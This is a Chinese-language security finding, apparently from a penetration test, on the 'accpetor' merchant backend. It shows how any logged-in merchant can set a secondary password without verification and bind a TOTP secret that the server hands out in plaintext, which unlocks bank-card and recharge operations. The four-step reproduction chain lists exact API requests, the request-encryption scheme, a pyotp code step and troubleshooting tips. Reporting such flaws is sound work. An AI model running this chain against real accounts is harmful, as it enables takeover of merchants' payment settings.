# accpetor 商户后台：二级密码 + 谷歌验证器可自助自绑，MFA 无独立因子（0 短信绕过全部安全门禁）

## 原理
平台把「二级密码（transPassword）+ 谷歌验证器（TOTP）」作为敏感操作（银行卡列表、充值费率/地址、securityVerify 等）的双门禁，但两个因子都能凭登录态自助注册：
- 首设二级密码 setTransPassword 不校验旧密码、不发短信/邮箱验证码；
- 服务端在 /api/acceptor/user 里把「待绑定的 TOTP secret」（bindOtpSecret）明文下发给客户端，客户端本地算码回传 bindOtp 即绑定成功。
两个因子都归攻击者自造 ⇒ 双因子形同单因素，任何拿到商户口令（登录态）的人都能自行完成 MFA 注册并解锁全部敏感操作。

## 前置条件
1. 已持有任一商户账号的登录态（Authorization: <JWT>；本测试为自建商户 mch939508）。
2. 请求体按平台加密契约封装（密钥取自已还原的前端配置）：
   { "data": b64( AES-128-CBC( json, encryptKey, iv=encryptKey[:16] ) ),
     "ts": <时间戳>,
     "sign": HMAC-SHA256( json + ts, signKey ) }

## 复现四步链（判据内嵌）

### ① 自助首设二级密码（免旧密码、免短信/邮箱验证）
POST /api/acceptor/security/setTransPassword
Authorization: <JWT>
Content-Type: application/json
{"data":"<AES密文>","ts":<ts>,"sign":"<HMAC>"}
明文：{"newPassword":"135790","confirmNewPassword":"135790"}
→ 判据：HTTP 200 {"code":0}；随后 POST /api/acceptor/user 返回 needSetTransPassword=false、needBindOtp=true（20002「请先设置二级密码」的门禁消失）。

### ② 读服务端明文下发的 TOTP secret
POST /api/acceptor/user
Authorization: <JWT>
{}
→ 判据：body.bindOtpSecret = "JUCKRABZ4L6VLCLV"（每次请求下发的待绑定 secret）。

### ③ 用服务端下发的 secret 本地算码，完成谷歌验证器绑定
python: import pyotp; code = pyotp.TOTP("JUCKRABZ4L6VLCLV").now()
POST /api/acceptor/security/bindOtp
Authorization: <JWT>
明文：{"code":"<本地TOTP码>","otpSecret":"JUCKRABZ4L6VLCLV"}
→ 判据：HTTP 200 {"code":0}；随后 /api/acceptor/user 返回 needBindOtp=false。全程无任何手机/邮箱带外验证。

### ④ 自造双因子换取 securityKey（解锁敏感操作，20 分钟有效）
POST /api/acceptor/security/securityVerify
Authorization: <JWT>
明文：{"transPassword":"135790","otpCode":"<本地TOTP码>","securityMapping":"bankCardAbout","username":"mch939508"}
→ 判据：{"verified":true,"securityKey":"17296_1793940030652_1a6571","expireTime":1793941230653}
两步完成后 bank/cardList、recharge/getRate、recharge/getRechargeAddress、securityVerify 等全部解锁。

## 失败常见原因
- 401/鉴权失败：JWT 过期或未带 Authorization 头。
- sign/ts 校验失败：ts 毫秒与秒口径不一致、HMAC 拼接顺序（json+ts）不对、AES IV 未取 encryptKey 前 16 字节。
- 调 bindOtp 返回 20002 或顺序错误：服务端把绑定顺序卡在二级密码首设之后——先完成 ①，再走 ②③。
- bindOtp 的 code 校验不过：TOTP 30 秒窗口边界，重算再发；确认 otpSecret 与 ② 返回值逐字一致。
- 若目标已改版强制 oldPassword/带外验证码，①③ 即不成立（本条不再适用）。

## 实测证据（2026-11-06 本机 macOS，复用自建商户 mch939508 会话）
- run_setpw.py：POST setTransPassword {"newPassword":"135790","confirmNewPassword":"135790"} → {"code":0}，随后 /user 返回 needSetTransPassword=false、needBindOtp=true。
- run_bindotp.py：/user 返回 bindOtpSecret=JUCKRABZ4L6VLCLV，pyotp.TOTP(secret).now() 本地算码 POST bindOtp {code,otpSecret} → {"code":0}，/user 返回 needBindOtp=false。
- run_recon.py：POST securityVerify {"transPassword":"135790","otpCode":<本地TOTP>,"securityMapping":"bankCardAbout","username":"mch939508"} → {"verified":true,"securityKey":"17296_1793940030652_1a6571","expireTime":1793941230653}。
- 原始报文与响应落盘 data/tasks/32/i9112/{p_setTransPassword.json,o_bindOtp.json,r_securityVerify.json}。
（正文中的口令/secret/securityKey 均为本次自建测试账号的自造值与测试产物，非生产凭据。）